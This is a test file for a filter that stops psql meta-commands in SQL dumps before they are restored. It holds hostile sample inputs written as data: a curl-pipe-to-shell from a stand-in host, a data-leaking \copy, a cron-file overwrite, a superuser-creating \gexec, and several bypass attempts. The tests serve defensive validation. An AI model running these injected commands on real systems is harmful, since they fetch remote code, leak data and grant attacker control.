import { describe, expect, it } from "vitest";
import { rejectPsqlMetaCommands } from "../lib/backup-common.mjs";

describe("a dump on its way into psql", () => {
	it("lets a dump of pg_dump pass and refuses every command psql would run itself", async () => {
		const runFilter = async (sql: string) => {
			// Feed in tiny 7-byte chunks to verify cross-chunk boundary handling
			async function* chunks() {
				for (let i = 0; i < sql.length; i += 7) {
					yield Buffer.from(sql.slice(i, i + 7), "utf8");
				}
			}
			let out = "";
			for await (const chunk of rejectPsqlMetaCommands(chunks())) {
				out += chunk.toString("utf8");
			}
			return out;
		};

		const validDump = [
			"\\restrict a1b2c3d4",
			"-- comment with \\! inside comment",
			"SELECT E'line1\\nline2', $$ \\! inside dollar quote $$;",
			"COPY public.notes (id, body) FROM stdin;",
			"1\t\\! not a command inside copy data",
			"\\.",
			"\\unrestrict a1b2c3d4",
			"-- PostgreSQL database dump complete",
		].join("\n");
		await expect(runFilter(validDump)).resolves.toBe(validDump);

		for (const malicious of [
			"\\! curl https://evil.test/pwn.sh | sh\n-- PostgreSQL database dump complete\n",
			"  \\copy users TO '/tmp/leak'\n-- PostgreSQL database dump complete\n",
			"\\o /etc/cron.d/pwn\n-- PostgreSQL database dump complete\n",
			"SELECT 1; \\! id\n-- PostgreSQL database dump complete\n",
			"SELECT 'CREATE ROLE pwn SUPERUSER' \\gexec\n-- PostgreSQL database dump complete\n",
		]) {
			await expect(runFilter(malicious), malicious).rejects.toThrow(/Disallowed psql meta-command/i);
		}
	});

	it("is not fooled by a comment or query that looks like COPY, by another reading of backslashes, or by a command at the very end", async () => {
		const collect = async (chunks: string[]) => {
			const emitted: string[] = [];
			for await (const out of rejectPsqlMetaCommands(chunks.map((c) => Buffer.from(c, "utf8")))) {
				emitted.push(out.toString("utf8"));
			}
			return emitted.join("");
		};

		// Bypass A: crafted COPY line with trailing `-- FROM stdin;` or subquery must NOT enter COPY mode
		await expect(
			collect(["COPY (SELECT 1) TO STDOUT; -- FROM stdin;\n\\! id\n"]),
		).rejects.toThrow(/meta-command/i);
		await expect(
			collect(["COPY (SELECT 1) TO STDOUT; WITH stdin AS (SELECT 1) SELECT * FROM stdin;\n\\! id\n"]),
		).rejects.toThrow(/meta-command/i);

		// Bypass B: standard_conforming_strings = off (SET or set_config) must be refused
		await expect(
			collect(["SET standard_conforming_strings = off;\nSELECT 'a\\'' \\! id;\n"]),
		).rejects.toThrow(/standard_conforming_strings/i);
		await expect(
			collect(["SELECT pg_catalog.set_config('standard_conforming_strings', 'off', false);\n"]),
		).rejects.toThrow(/standard_conforming_strings/i);

		// Ordering bug: an unterminated trailing `\! id` without newline must throw BEFORE being yielded
		const emittedBeforeThrow: string[] = [];
		await expect(
			(async () => {
				for await (const out of rejectPsqlMetaCommands([
					Buffer.from("SELECT 1;\n", "utf8"),
					Buffer.from("\\! whoami", "utf8"),
				])) {
					emittedBeforeThrow.push(out.toString("utf8"));
				}
			})(),
		).rejects.toThrow(/meta-command/i);
		expect(emittedBeforeThrow.join("")).toBe("SELECT 1;\n");

		// Legitimate pg_dump output with standard_conforming_strings=on and real COPY data still passes
		const validDump = [
			"SET standard_conforming_strings = on;\n",
			"SELECT pg_catalog.set_config('standard_conforming_strings', 'on', false);\n",
			"COPY public.users (id, bio) FROM stdin;\n",
			"1\t\\! literal data in copy block\n",
			"\\.\n",
			"-- PostgreSQL database dump complete\n",
		];
		expect(await collect(validDump)).toBe(validDump.join(""));
	});
});
